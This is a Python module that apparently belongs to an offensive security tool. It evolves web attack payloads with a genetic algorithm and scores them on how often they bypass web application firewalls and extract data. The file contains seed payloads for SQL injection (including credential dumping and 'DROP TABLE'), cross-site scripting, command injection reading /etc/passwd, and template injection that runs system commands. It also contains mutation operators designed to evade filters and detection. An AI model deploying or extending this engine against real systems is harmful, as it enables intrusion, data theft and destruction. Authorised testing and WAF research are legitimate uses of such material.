"""
Evolutionary Payload Engine — Genetic algorithms for exploit payload generation.

Evolves exploit payloads over generations using:
- Fitness function: WAF bypass rate + data extraction success
- Crossover: combine successful payload fragments
- Mutation: grammar-aware transformations (understands SQL, JS, HTML context)
- Selection: tournament selection favoring successful bypasses

After millions of runs, VEXT builds the most comprehensive exploit payload
library ever created — payloads that no human or scanner has seen before.

Based on WAF-A-MoLE (2020), BWAFSQLi (2025), and SemFuzz (2025).
"""

from __future__ import annotations

import hashlib
import json
import logging
import random
import re
import time
import uuid
from dataclasses import dataclass, field
from typing import Any, Callable, Dict, List, Optional, Set, Tuple

logger = logging.getLogger(__name__)


# ---------------------------------------------------------------------------
# Payload genome
# ---------------------------------------------------------------------------

@dataclass
class Payload:
    """A single evolved payload."""
    payload_id: str = ""
    raw: str = ""                           # The actual payload string
    vuln_type: str = ""                     # sqli, xss, ssti, cmdi, etc.
    context: str = ""                       # html_attr, html_tag, js_string, sql_where, etc.
    generation: int = 0
    fitness: float = 0.0                    # 0.0-1.0 (higher = better)
    parent_ids: List[str] = field(default_factory=list)
    mutations_applied: List[str] = field(default_factory=list)
    waf_bypass_count: int = 0               # Times this payload bypassed a WAF
    waf_block_count: int = 0                # Times this was blocked
    data_extracted: bool = False            # Did it successfully extract data?
    targets_tested: int = 0
    hash: str = ""                          # SHA-256 of raw payload
    created_at: float = 0.0

    def __post_init__(self):
        if not self.payload_id:
            self.payload_id = f"pay-{uuid.uuid4().hex[:10]}"
        if not self.hash and self.raw:
            self.hash = hashlib.sha256(self.raw.encode()).hexdigest()[:16]
        if not self.created_at:
            self.created_at = time.time()

    @property
    def bypass_rate(self) -> float:
        total = self.waf_bypass_count + self.waf_block_count
        return self.waf_bypass_count / max(total, 1)


@dataclass
class PayloadPopulation:
    """A population of payloads for one vuln_type + context."""
    population_id: str = ""
    vuln_type: str = ""
    context: str = ""
    generation: int = 0
    payloads: List[Payload] = field(default_factory=list)
    best_fitness: float = 0.0
    avg_fitness: float = 0.0
    total_evaluations: int = 0
    created_at: float = 0.0

    def __post_init__(self):
        if not self.population_id:
            self.population_id = f"pop-{uuid.uuid4().hex[:8]}"
        if not self.created_at:
            self.created_at = time.time()


# ---------------------------------------------------------------------------
# Grammar-aware mutations
# ---------------------------------------------------------------------------

# SQL mutation operators
SQL_MUTATIONS: Dict[str, List[Callable[[str], str]]] = {
    "case_swap": [
        lambda s: re.sub(r'\bSELECT\b', 'SeLeCt', s, flags=re.I),
        lambda s: re.sub(r'\bUNION\b', 'UnIoN', s, flags=re.I),
        lambda s: re.sub(r'\bFROM\b', 'FrOm', s, flags=re.I),
        lambda s: re.sub(r'\bWHERE\b', 'WhErE', s, flags=re.I),
        lambda s: re.sub(r'\bAND\b', 'AnD', s, flags=re.I),
        lambda s: re.sub(r'\bOR\b', 'oR', s, flags=re.I),
    ],
    "whitespace_sub": [
        lambda s: s.replace(" ", "/**/"),
        lambda s: s.replace(" ", "%09"),
        lambda s: s.replace(" ", "%0a"),
        lambda s: s.replace(" ", "%0d"),
        lambda s: s.replace(" ", "/*!*/"),
        lambda s: s.replace(" ", "%00"),
    ],
    "comment_inject": [
        lambda s: s.replace("SELECT", "SELECT/*bypass*/"),
        lambda s: s.replace("UNION", "UNION/*!50000*/"),
        lambda s: s.replace("FROM", "/*!FROM*/"),
        lambda s: "/*!32302" + s + "*/",
    ],
    "encoding": [
        lambda s: "".join(f"%{ord(c):02x}" if c in "' \"<>" else c for c in s),  # URL encode specials
        lambda s: s.replace("'", "\\x27"),
        lambda s: s.replace("'", "%27"),
        lambda s: s.replace("=", " LIKE "),
        lambda s: s.replace("OR", "||"),
    ],
    "function_sub": [
        lambda s: s.replace("CONCAT(", "CONCAT_WS(0x2c,"),
        lambda s: s.replace("@@version", "VERSION()"),
        lambda s: s.replace("SLEEP(", "BENCHMARK(10000000,SHA1("),
        lambda s: s.replace("SUBSTRING(", "MID("),
    ],
    "quote_escape": [
        lambda s: s.replace("'", "''"),
        lambda s: s.replace("'", "\\047"),
        lambda s: s.replace("'", "CHAR(39)"),
        lambda s: s.replace("\"", "CHAR(34)"),
    ],
}

# XSS mutation operators
XSS_MUTATIONS: Dict[str, List[Callable[[str], str]]] = {
    "tag_swap": [
        lambda s: s.replace("<script>", "<svg onload="),
        lambda s: s.replace("<script>", "<img src=x onerror="),
        lambda s: s.replace("<script>", "<body onload="),
        lambda s: s.replace("<script>", "<details open ontoggle="),
        lambda s: s.replace("<script>", "<marquee onstart="),
        lambda s: s.replace("<script>", "<video onerror=").replace("</script>", ">"),
    ],
    "encoding": [
        lambda s: s.replace("<", "&#60;").replace(">", "&#62;"),  # HTML entities
        lambda s: s.replace("<", "\\x3c").replace(">", "\\x3e"),   # JS hex
        lambda s: s.replace("<", "\\u003c").replace(">", "\\u003e"), # Unicode
        lambda s: s.replace("alert", "\\x61\\x6c\\x65\\x72\\x74"),
        lambda s: s.replace("alert", "al\\u0065rt"),
    ],
    "function_sub": [
        lambda s: s.replace("alert(1)", "confirm(1)"),
        lambda s: s.replace("alert(1)", "prompt(1)"),
        lambda s: s.replace("alert(1)", "console.log(1)"),
        lambda s: s.replace("alert(", "window['alert']("),
        lambda s: s.replace("alert(", "self['al'+'ert']("),
        lambda s: s.replace("alert(1)", "top[/al/.source+/ert/.source](1)"),
    ],
    "event_swap": [
        lambda s: s.replace("onerror", "onload"),
        lambda s: s.replace("onerror", "onfocus"),
        lambda s: s.replace("onerror", "onmouseover"),
        lambda s: s.replace("onerror", "onauxclick"),
    ],
    "csp_bypass": [
        lambda s: s.replace("<script>", "<script nonce=''>"),
        lambda s: f"<base href='javascript://{s}//'>",
        lambda s: f"<object data='javascript:{s}'>",
    ],
}

# Command injection mutation operators
CMDI_MUTATIONS: Dict[str, List[Callable[[str], str]]] = {
    "separator_swap": [
        lambda s: s.replace(";", "|"),
        lambda s: s.replace(";", "&&"),
        lambda s: s.replace(";", "||"),
        lambda s: s.replace(";", "\n"),
        lambda s: s.replace(";", "%0a"),
        lambda s: s.replace(";", "`"),
    ],
    "command_sub": [
        lambda s: s.replace("cat ", "/bin/cat "),
        lambda s: s.replace("id", "/usr/bin/id"),
        lambda s: s.replace("cat", "less"),
        lambda s: s.replace("cat", "head -100"),
        lambda s: s.replace("whoami", "id"),
        lambda s: s.replace("ls", "find . -maxdepth 1"),
    ],
    "encoding": [
        lambda s: s.replace(" ", "${IFS}"),
        lambda s: s.replace(" ", "$IFS$9"),
        lambda s: s.replace(" ", "{,}"),
        lambda s: "".join(f"\\x{ord(c):02x}" if c.isalpha() else c for c in s),
    ],
    "wildcard": [
        lambda s: s.replace("cat", "c?t"),
        lambda s: s.replace("etc", "e?c"),
        lambda s: s.replace("passwd", "p?sswd"),
        lambda s: s.replace("/bin/", "/???/"),
    ],
}

SSTI_MUTATIONS: Dict[str, List[Callable[[str], str]]] = {
    "template_swap": [
        lambda s: s.replace("{{", "${"),
        lambda s: s.replace("}}", "}"),
        lambda s: s.replace("{{", "#{"),
        lambda s: s.replace("{{", "<%=").replace("}}", "%>"),
    ],
    "class_traverse": [
        lambda s: s.replace("__class__", "__class__.__mro__[1]"),
        lambda s: s.replace("__subclasses__", "__subclasses__()"),
        lambda s: s.replace("os.popen", "__import__('os').popen"),
    ],
}

MUTATION_REGISTRY: Dict[str, Dict[str, List[Callable[[str], str]]]] = {
    "sqli": SQL_MUTATIONS,
    "xss": XSS_MUTATIONS,
    "xss_reflected": XSS_MUTATIONS,
    "xss_stored": XSS_MUTATIONS,
    "command_injection": CMDI_MUTATIONS,
    "ssti": SSTI_MUTATIONS,
}


# ---------------------------------------------------------------------------
# Seed payloads — the starting gene pool
# ---------------------------------------------------------------------------

SEED_PAYLOADS: Dict[str, List[str]] = {
    "sqli": [
        "' OR 1=1--",
        "' UNION SELECT NULL,NULL--",
        "' AND 1=CONVERT(int,(SELECT @@version))--",
        "' AND SLEEP(5)--",
        "1' ORDER BY 1--",
        "admin'--",
        "' OR '1'='1",
        "1; DROP TABLE users--",
        "' UNION SELECT username,password FROM users--",
        "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))--",
    ],
    "xss": [
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "<svg onload=alert(1)>",
        "javascript:alert(1)",
        "\"><script>alert(1)</script>",
        "'-alert(1)-'",
        "<details open ontoggle=alert(1)>",
        "<iframe src=javascript:alert(1)>",
        "<body onload=alert(1)>",
        "{{constructor.constructor('alert(1)')()}}",
    ],
    "command_injection": [
        "; id",
        "| id",
        "& id",
        "`id`",
        "$(id)",
        "; cat /etc/passwd",
        "| whoami",
        "\nid\n",
        ";${IFS}id",
        "$(cat${IFS}/etc/passwd)",
    ],
    "ssti": [
        "{{7*7}}",
        "${7*7}",
        "#{7*7}",
        "{{config}}",
        "{{self.__class__.__mro__}}",
        "${T(java.lang.Runtime).getRuntime().exec('id')}",
        "{{''.__class__.__mro__[1].__subclasses__()}}",
        "<%= 7*7 %>",
        "{{request.application.__globals__}}",
        "{{lipsum.__globals__['os'].popen('id').read()}}",
    ],
}


# ---------------------------------------------------------------------------
# Evolutionary Engine
# ---------------------------------------------------------------------------

class PayloadEvolutionEngine:
    """
    Evolves exploit payloads using genetic algorithms.

    Each vulnerability type has a population of payloads that evolve
    based on real-world testing results. Successful payloads (bypass WAF,
    extract data) have higher fitness and are more likely to reproduce.
    """

    def __init__(
        self,
        population_size: int = 100,
        mutation_rate: float = 0.3,
        crossover_rate: float = 0.5,
        tournament_size: int = 5,
        elite_fraction: float = 0.1,
        redis_client=None,
    ):
        self.population_size = population_size
        self.mutation_rate = mutation_rate
        self.crossover_rate = crossover_rate
        self.tournament_size = tournament_size
        self.elite_count = max(1, int(population_size * elite_fraction))
        self._redis = redis_client
        self._populations: Dict[str, PayloadPopulation] = {}
        self._global_genome: Dict[str, List[Payload]] = {}  # Hall of fame per vuln_type

    # -----------------------------------------------------------------------
    # Population management
    # -----------------------------------------------------------------------

    def initialize_population(self, vuln_type: str, context: str = "default") -> PayloadPopulation:
        """Create initial population from seed payloads."""
        pop_key = f"{vuln_type}:{context}"
        if pop_key in self._populations:
            return self._populations[pop_key]

        seeds = SEED_PAYLOADS.get(vuln_type, SEED_PAYLOADS.get("sqli", []))
        payloads = []

        # Add seeds
        for seed in seeds:
            payloads.append(Payload(
                raw=seed,
                vuln_type=vuln_type,
                context=context,
                generation=0,
                fitness=0.5,  # Neutral fitness for seeds
            ))

        # Fill remaining with mutations of seeds
        while len(payloads) < self.population_size:
            parent = random.choice(seeds)
            mutated = self._mutate(parent, vuln_type)
            if mutated != parent:  # Only add if actually mutated
                payloads.append(Payload(
                    raw=mutated,
                    vuln_type=vuln_type,
                    context=context,
                    generation=0,
                    fitness=0.3,
                ))

        pop = PayloadPopulation(
            vuln_type=vuln_type,
            context=context,
            payloads=payloads[:self.population_size],
        )
        self._populations[pop_key] = pop

        logger.info(
            "PayloadEvolution: initialized %s:%s population with %d payloads",
            vuln_type, context, len(pop.payloads),
        )
        return pop

    def get_payloads(
        self,
        vuln_type: str,
        context: str = "default",
        count: int = 10,
        strategy: str = "mixed",
    ) -> List[str]:
        """
        Get payloads for testing.

        Strategies:
        - "elite": top-fitness payloads only
        - "explore": random selection with mutation
        - "mixed": 50% elite + 50% mutated (default)
        """
        pop_key = f"{vuln_type}:{context}"
        pop = self._populations.get(pop_key)
        if not pop:
            pop = self.initialize_population(vuln_type, context)

        sorted_payloads = sorted(pop.payloads, key=lambda p: p.fitness, reverse=True)

        if strategy == "elite":
            return [p.raw for p in sorted_payloads[:count]]
        elif strategy == "explore":
            selected = random.sample(pop.payloads, min(count, len(pop.payloads)))
            return [self._mutate(p.raw, vuln_type) for p in selected]
        else:  # mixed
            elite_count = count // 2
            explore_count = count - elite_count
            elite = [p.raw for p in sorted_payloads[:elite_count]]
            explore = [
                self._mutate(random.choice(pop.payloads).raw, vuln_type)
                for _ in range(explore_count)
            ]
            return elite + explore

    # -----------------------------------------------------------------------
    # Fitness evaluation — called with real test results
    # -----------------------------------------------------------------------

    def report_result(
        self,
        vuln_type: str,
        payload_raw: str,
        bypassed_waf: bool = False,
        blocked_by_waf: bool = False,
        data_extracted: bool = False,
        triggered_detection: bool = False,
        context: str = "default",
    ) -> None:
        """
        Report the result of testing a payload.

        This is the fitness signal — how the population evolves.
        """
        pop_key = f"{vuln_type}:{context}"
        pop = self._populations.get(pop_key)
        if not pop:
            return

        # Find the payload
        payload_hash = hashlib.sha256(payload_raw.encode()).hexdigest()[:16]
        target_payload = None
        for p in pop.payloads:
            if p.hash == payload_hash or p.raw == payload_raw:
                target_payload = p
                break

        if not target_payload:
            # Payload from mutation — add to population
            target_payload = Payload(
                raw=payload_raw,
                vuln_type=vuln_type,
                context=context,
                generation=pop.generation,
            )
            pop.payloads.append(target_payload)

        # Update fitness
        target_payload.targets_tested += 1
        if bypassed_waf:
            target_payload.waf_bypass_count += 1
        if blocked_by_waf:
            target_payload.waf_block_count += 1
        if data_extracted:
            target_payload.data_extracted = True

        # Calculate fitness: weighted combination
        target_payload.fitness = self._calculate_fitness(target_payload)
        pop.total_evaluations += 1

        # Add to global genome if exceptional
        if target_payload.fitness > 0.8:
            self._add_to_genome(target_payload)

        # Share globally if WAF bypass discovered
        if bypassed_waf and self._redis:
            self._share_bypass(target_payload)

    def evolve_generation(self, vuln_type: str, context: str = "default") -> Dict[str, Any]:
        """
        Evolve to the next generation.

        Called periodically (e.g., every 50 evaluations or at run end).
        """
        pop_key = f"{vuln_type}:{context}"
        pop = self._populations.get(pop_key)
        if not pop or len(pop.payloads) < 4:
            return {"evolved": False, "reason": "insufficient population"}

        old_avg_fitness = sum(p.fitness for p in pop.payloads) / len(pop.payloads)

        # Sort by fitness
        sorted_pop = sorted(pop.payloads, key=lambda p: p.fitness, reverse=True)

        # Elite selection — keep top performers unchanged
        new_generation: List[Payload] = []
        for p in sorted_pop[:self.elite_count]:
            elite = Payload(
                raw=p.raw,
                vuln_type=vuln_type,
                context=context,
                generation=pop.generation + 1,
                fitness=p.fitness * 0.95,  # Slight decay to prevent stagnation
                parent_ids=[p.payload_id],
            )
            new_generation.append(elite)

        # Fill remaining via tournament selection + crossover + mutation
        while len(new_generation) < self.population_size:
            if random.random() < self.crossover_rate and len(sorted_pop) >= 2:
                # Crossover
                parent_a = self._tournament_select(sorted_pop)
                parent_b = self._tournament_select(sorted_pop)
                child_raw = self._crossover(parent_a.raw, parent_b.raw, vuln_type)
                parent_ids = [parent_a.payload_id, parent_b.payload_id]
            else:
                # Mutation only
                parent = self._tournament_select(sorted_pop)
                child_raw = parent.raw
                parent_ids = [parent.payload_id]

            # Apply mutation
            mutations_applied = []
            if random.random() < self.mutation_rate:
                child_raw, mutation_name = self._mutate_tracked(child_raw, vuln_type)
                if mutation_name:
                    mutations_applied.append(mutation_name)

            child = Payload(
                raw=child_raw,
                vuln_type=vuln_type,
                context=context,
                generation=pop.generation + 1,
                fitness=0.3,  # Start neutral
                parent_ids=parent_ids,
                mutations_applied=mutations_applied,
            )
            new_generation.append(child)

        # Replace population
        pop.payloads = new_generation[:self.population_size]
        pop.generation += 1
        pop.best_fitness = max(p.fitness for p in pop.payloads)
        pop.avg_fitness = sum(p.fitness for p in pop.payloads) / len(pop.payloads)

        logger.info(
            "PayloadEvolution: evolved %s:%s gen %d → avg_fitness %.3f (was %.3f), best %.3f",
            vuln_type, context, pop.generation, pop.avg_fitness, old_avg_fitness, pop.best_fitness,
        )

        return {
            "evolved": True,
            "generation": pop.generation,
            "population_size": len(pop.payloads),
            "best_fitness": pop.best_fitness,
            "avg_fitness": pop.avg_fitness,
            "improvement": pop.avg_fitness - old_avg_fitness,
        }

    # -----------------------------------------------------------------------
    # Global payload genome — hall of fame
    # -----------------------------------------------------------------------

    def get_genome_payloads(self, vuln_type: str, count: int = 20) -> List[str]:
        """Get top payloads from the global genome (hall of fame)."""
        genome = self._global_genome.get(vuln_type, [])
        sorted_genome = sorted(genome, key=lambda p: p.fitness, reverse=True)
        return [p.raw for p in sorted_genome[:count]]

    def get_genome_stats(self) -> Dict[str, Any]:
        """Statistics about the global payload genome."""
        return {
            vuln_type: {
                "total_payloads": len(payloads),
                "avg_fitness": sum(p.fitness for p in payloads) / max(len(payloads), 1),
                "best_fitness": max((p.fitness for p in payloads), default=0),
                "total_waf_bypasses": sum(p.waf_bypass_count for p in payloads),
                "data_extraction_rate": sum(1 for p in payloads if p.data_extracted) / max(len(payloads), 1),
            }
            for vuln_type, payloads in self._global_genome.items()
        }

    # -----------------------------------------------------------------------
    # Internal helpers
    # -----------------------------------------------------------------------

    def _calculate_fitness(self, payload: Payload) -> float:
        """Calculate fitness score for a payload."""
        score = 0.0

        # WAF bypass rate (40% weight)
        score += payload.bypass_rate * 0.4

        # Data extraction (30% weight)
        if payload.data_extracted:
            score += 0.3

        # Sample size confidence (20% weight)
        confidence = min(payload.targets_tested / 5, 1.0)
        score += confidence * 0.2

        # Novelty bonus: newer payloads get slight boost (10% weight)
        age_days = (time.time() - payload.created_at) / 86400
        freshness = max(0, 1.0 - age_days / 30)
        score += freshness * 0.1

        return min(score, 1.0)

    def _tournament_select(self, population: List[Payload]) -> Payload:
        """Tournament selection — pick best from random subset."""
        tournament = random.sample(
            population,
            min(self.tournament_size, len(population)),
        )
        return max(tournament, key=lambda p: p.fitness)

    def _crossover(self, parent_a: str, parent_b: str, vuln_type: str) -> str:
        """
        Crossover two payloads to create offspring.

        Uses single-point crossover at a meaningful boundary
        (space, special character, etc.).
        """
        # Find crossover points at token boundaries
        tokens_a = self._tokenize(parent_a)
        tokens_b = self._tokenize(parent_b)

        if len(tokens_a) < 2 or len(tokens_b) < 2:
            return parent_a  # Can't crossover single-token payloads

        # Single-point crossover
        point_a = random.randint(1, len(tokens_a) - 1)
        point_b = random.randint(1, len(tokens_b) - 1)

        child_tokens = tokens_a[:point_a] + tokens_b[point_b:]
        return "".join(child_tokens)

    def _mutate(self, payload: str, vuln_type: str) -> str:
        """Apply a random grammar-aware mutation."""
        mutations = MUTATION_REGISTRY.get(vuln_type, SQL_MUTATIONS)
        if not mutations:
            return payload

        # Pick a random mutation category
        category = random.choice(list(mutations.keys()))
        operators = mutations[category]
        if not operators:
            return payload

        operator = random.choice(operators)
        try:
            return operator(payload)
        except Exception:
            return payload

    def _mutate_tracked(self, payload: str, vuln_type: str) -> Tuple[str, str]:
        """Apply mutation and return (result, mutation_name)."""
        mutations = MUTATION_REGISTRY.get(vuln_type, SQL_MUTATIONS)
        if not mutations:
            return payload, ""

        category = random.choice(list(mutations.keys()))
        operators = mutations[category]
        if not operators:
            return payload, ""

        operator = random.choice(operators)
        try:
            result = operator(payload)
            return result, category
        except Exception:
            return payload, ""

    def _tokenize(self, payload: str) -> List[str]:
        """Split payload into meaningful tokens for crossover."""
        # Split on spaces, special characters, but keep delimiters
        tokens = re.split(r'(\s+|[<>(){}\'";|&`$])', payload)
        return [t for t in tokens if t]

    def _add_to_genome(self, payload: Payload) -> None:
        """Add an exceptional payload to the global genome."""
        genome = self._global_genome.setdefault(payload.vuln_type, [])

        # Check for duplicate
        for existing in genome:
            if existing.hash == payload.hash:
                # Update stats
                existing.waf_bypass_count = max(existing.waf_bypass_count, payload.waf_bypass_count)
                existing.fitness = max(existing.fitness, payload.fitness)
                return

        genome.append(payload)

        # Cap genome size per vuln type
        if len(genome) > 500:
            genome.sort(key=lambda p: p.fitness, reverse=True)
            self._global_genome[payload.vuln_type] = genome[:500]

    def _share_bypass(self, payload: Payload) -> None:
        """Share successful bypass payload globally via Redis."""
        if not self._redis:
            return
        try:
            self._redis.xadd(
                "global:evolved_payloads",
                {
                    "data": json.dumps({
                        "vuln_type": payload.vuln_type,
                        "payload": payload.raw,
                        "fitness": payload.fitness,
                        "generation": payload.generation,
                        "bypass_rate": payload.bypass_rate,
                        "mutations": payload.mutations_applied,
                    })
                },
                maxlen=5000,
            )
        except Exception as exc:
            logger.warning("PayloadEvolution: share failed: %s", exc)
